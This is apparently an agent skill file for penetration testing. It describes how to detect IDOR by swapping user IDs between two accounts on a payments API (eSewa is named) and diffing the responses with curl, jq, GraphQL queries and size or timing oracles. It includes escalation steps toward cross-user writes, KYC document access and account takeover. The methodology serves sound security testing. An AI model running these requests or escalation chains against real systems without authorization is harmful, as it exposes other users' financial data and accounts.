---
name: cross-user-response-diff
description: "Systematically compare API responses between two authenticated users to detect IDOR, data leakage, and access control failures through structured response field differencing."
---

## When to use

- Two test accounts are available with valid authentication tokens.
- You need to systematically verify that API responses are properly scoped to the authenticated user.
- Complements IDOR testing by providing a structured comparison methodology.

## Recording Proxy

All HTTP requests during testing MUST go through the recording proxy for L3 evidence capture:

```bash
curl -sS --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -H "Authorization: Bearer TOKEN" \
  "https://TARGET/api/endpoint"
```

Key flags:
- `--proxy http://127.0.0.1:8788` — route through MITM recording proxy
- `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` — trust the proxy CA
- `-sS` — silent with errors shown
- `-w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n"` — log status and size
- Maximum rate: 5 requests per second

## Procedure

### Phase 1 — Establish baselines

1. Authenticate both accounts and capture bearer tokens.
2. For each user-accessible endpoint, make a legitimate request with each account's own token.
3. Record the full response body for both — these are the "own-data baselines."

### Phase 2 — Cross-access requests

For each endpoint, make cross-account requests:
- Token A + endpoint that should return B's data (by swapping user ID in path/query).
- Token B + endpoint that should return A's data.

### Phase 3 — Structured response comparison

For each cross-access response, compare against both baselines:

```
Response from: Token A requesting B's resource
Compare with:  B's own-data baseline (legitimate B response)
Compare with:  A's own-data baseline (legitimate A response)
```

Decision matrix:

| Cross-access matches... | Verdict |
|---|---|
| B's baseline exactly | **CONFIRMED IDOR** — A got B's real data |
| A's baseline exactly | Access control working — server returned A's own data regardless of ID |
| Neither (empty/error) | Access control working — server rejected or returned nothing |
| Partial B data | **PARTIAL IDOR** — some fields leak, some are filtered |

### Phase 4 — Field-level analysis

For JSON responses, compare specific field categories:

1. **Identity fields**: username, esewa_id, email, phone — do they match the token owner or the requested ID?
2. **Financial fields**: balance, transaction amounts — do they match the other user's known values?
3. **Metadata fields**: created_at, last_login, device_id — do they differ between users as expected?
4. **Internal fields**: user_id, cas_id, internal_ip — are they present and whose are they?

### Phase 5 — Edge cases

1. **Empty ID**: Remove the user identifier entirely — whose data comes back?
2. **Own ID explicitly**: Does specifying your own ID differ from omitting it?
3. **Non-existent ID**: Try a fake esewa_id — error message vs empty response vs 404.
4. **Numeric ID variants**: If numeric, try 0, -1, MAX_INT.

## Evidence format

For each endpoint tested, record:

```
Endpoint: GET /api-gw/esewa-user/api/gprs/user/profile
Token A + A's ID → 200: {"esewa_id":"9843755767","name":"User A",...}
Token A + B's ID → ???: [response]
Token B + B's ID → 200: {"esewa_id":"9845234567","name":"User B",...}
Verdict: [IDOR/NO IDOR/PARTIAL] — [explanation]
```

## Advanced techniques

### Automated jq-based response diff

```bash
# Capture both baselines and cross-access in one pass
A_OWN=$(curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -H "Authorization: Bearer TOKEN_A" "https://TARGET/api/users/USER_A_ID/profile")
B_OWN=$(curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -H "Authorization: Bearer TOKEN_B" "https://TARGET/api/users/USER_B_ID/profile")
A_CROSS=$(curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -H "Authorization: Bearer TOKEN_A" "https://TARGET/api/users/USER_B_ID/profile")

# Deep structural diff — extract all leaf keys and compare
echo "$B_OWN" | jq -S '[paths(scalars) as $p | {key: ($p | join(".")), val: getpath($p)}]' > /tmp/b_own.json
echo "$A_CROSS" | jq -S '[paths(scalars) as $p | {key: ($p | join(".")), val: getpath($p)}]' > /tmp/a_cross.json
diff <(jq -r '.[] | "\(.key)=\(.val)"' /tmp/b_own.json) \
     <(jq -r '.[] | "\(.key)=\(.val)"' /tmp/a_cross.json)
# Identical output = CONFIRMED IDOR (A got B's exact data)
```

### GraphQL-specific cross-user diff

```bash
# Many apps use GraphQL where user scoping bugs hide in nested resolvers
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -X POST "https://TARGET/graphql" \
  -H "Authorization: Bearer TOKEN_A" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ user(id:\"USER_B_ID\") { email phone balance kycStatus transactions { amount } } }"}'
```

### Response size oracle (blind IDOR detection)

When response bodies are encrypted or opaque, compare `Content-Length` or `SIZE`:
```bash
# Same endpoint, different user IDs — if sizes match another user's baseline, likely IDOR
for ID in USER_A_ID USER_B_ID USER_C_ID NONEXIST_ID; do
  SIZE=$(curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
    -o /dev/null -w "%{size_download}" \
    -H "Authorization: Bearer TOKEN_A" "https://TARGET/api/users/$ID/profile")
  echo "$ID → $SIZE bytes"
done
# Pattern: own ID and cross ID return same large size; nonexistent returns small → IDOR
```

### Timing-based cross-user detection

```bash
# Measure response time — a cache hit for user A's own data vs fresh DB query for B's data
# can confirm the server is actually fetching B's record
for i in $(seq 1 5); do
  curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
    -o /dev/null -w "own: %{time_total}s\n" \
    -H "Authorization: Bearer TOKEN_A" "https://TARGET/api/users/USER_A_ID/profile"
  curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
    -o /dev/null -w "cross: %{time_total}s\n" \
    -H "Authorization: Bearer TOKEN_A" "https://TARGET/api/users/USER_B_ID/profile"
done
```

### Diff patterns for common data leakage

| Diff result | Interpretation | Severity |
|---|---|---|
| Cross-access returns B's exact JSON | Full IDOR — no access control on this endpoint | Critical (financial) / High (PII) |
| Cross-access returns B's data minus sensitive fields | Partial IDOR — filtering applied but incomplete | Medium–High |
| Cross-access returns A's own data despite B's ID | Server ignores ID param, uses token — secure | Not a finding |
| Cross-access returns 403/404 | Proper authorization enforcement | Not a finding |
| Cross-access returns different error for valid vs invalid ID | User enumeration oracle | Low |
| Response sizes differ between valid cross-user and invalid ID | Blind IDOR indicator — investigate further | Medium (needs confirmation) |

### Escalation chains from confirmed diff

- **Read IDOR → Write IDOR**: If GET leaks data, test PUT/PATCH/DELETE on the same resource with cross-user token
- **Profile IDOR → KYC document IDOR**: User ID from profile leak → try `/users/{id}/kyc-documents`
- **Balance IDOR → Transaction IDOR**: Confirmed balance leak → try `/users/{id}/transactions` for full history
- **Metadata IDOR → Account takeover**: Internal fields (cas_id, session tokens in response) → replay for ATO

## What to report

- **Critical**: Full financial data (balance, transactions) accessible cross-user.
- **High**: PII (profile, KYC data) accessible cross-user.
- **Medium**: Non-sensitive but user-specific data leaks (preferences, settings).
- **Low**: User existence confirmable via different error responses for valid vs invalid IDs.
